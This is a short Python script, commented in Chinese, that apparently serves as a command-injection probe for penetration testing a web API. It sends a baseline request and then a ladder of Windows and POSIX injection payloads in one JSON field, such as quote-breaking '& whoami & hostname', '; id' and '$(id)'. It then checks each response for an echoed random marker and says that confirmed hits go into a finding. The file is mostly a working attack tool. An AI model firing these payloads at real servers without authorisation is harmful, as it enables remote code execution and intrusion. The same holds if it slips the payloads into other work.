#!/usr/bin/env python3
"""命令注入载荷阶梯探针（stdlib only）。

用法:
    python cmdi_probe.py --base http://127.0.0.1:8890 --path /api/render/run \
        --param filename --benign readme.txt [--token <jwt>]

依次发送 Windows cmd 与 POSIX 载荷，打印状态码与响应中被回显的 stdout。
命中判据：响应里出现随机标记 + whoami/hostname 输出。
"""
import argparse
import json
import os
import random
import string
import sys
import urllib.error
import urllib.request

# 本机回环请求不要走系统代理
_opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))


def post(base, path, payload_dict, token=None):
    url = base.rstrip("/") + path
    headers = {"Content-Type": "application/json"}
    if token:
        headers["Authorization"] = "Bearer " + token
    data = json.dumps(payload_dict).encode()
    req = urllib.request.Request(url, data=data, headers=headers, method="POST")
    try:
        with _opener.open(req, timeout=10) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:  # noqa: BLE001
        return -1, repr(e)


def make_payloads(marker):
    echo = "echo %s" % marker
    return [
        ("win-close+and", 'x" & %s & whoami & hostname & rem "' % echo),
        ("win-pipe", 'x" | whoami'),
        ("win-andand", 'x" && whoami'),
        ("win-nospace", 'x"&%s&whoami&rem"' % echo),
        ("win-envvar", 'x" & echo %USERNAME% & ver & rem "'),
        ("win-single-quote", "x' & whoami & rem '"),
        ("posix-semicolon", "x; %s; id; hostname" % echo),
        ("posix-pipe", "x | id"),
        ("posix-subshell", "x $(id)"),
    ]


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True)
    ap.add_argument("--path", required=True)
    ap.add_argument("--param", default="filename")
    ap.add_argument("--benign", default="readme.txt")
    ap.add_argument("--token", default=None)
    args = ap.parse_args()

    try:
        sys.stdout.reconfigure(encoding="utf-8")
    except Exception:  # noqa: BLE001
        pass

    marker = "PWN_" + "".join(random.choices(string.ascii_uppercase + string.digits, k=8))
    print("[*] marker:", marker)

    status, body = post(args.base, args.path, {args.param: args.benign}, args.token)
    print("[baseline] %s -> %s\n%s\n" % (args.benign, status, body[:800]))

    for name, payload in make_payloads(marker):
        status, body = post(args.base, args.path, {args.param: payload}, args.token)
        hit = marker in body
        print("[%s] status=%s marker_in_body=%s" % (name, status, hit))
        print("    payload: %r" % payload)
        print("    body:", body[:800].replace("\r", "\\r").replace("\n", "\\n"))
        print()

    print("[*] 命中结论：哪个载荷的 body 里同时有 %s 与 whoami/hostname 输出，" % marker)
    print("    就把该请求原文 + 该响应原文写进 finding；只有文件内容没有标记 = 不算 RCE。")


if __name__ == "__main__":
    main()
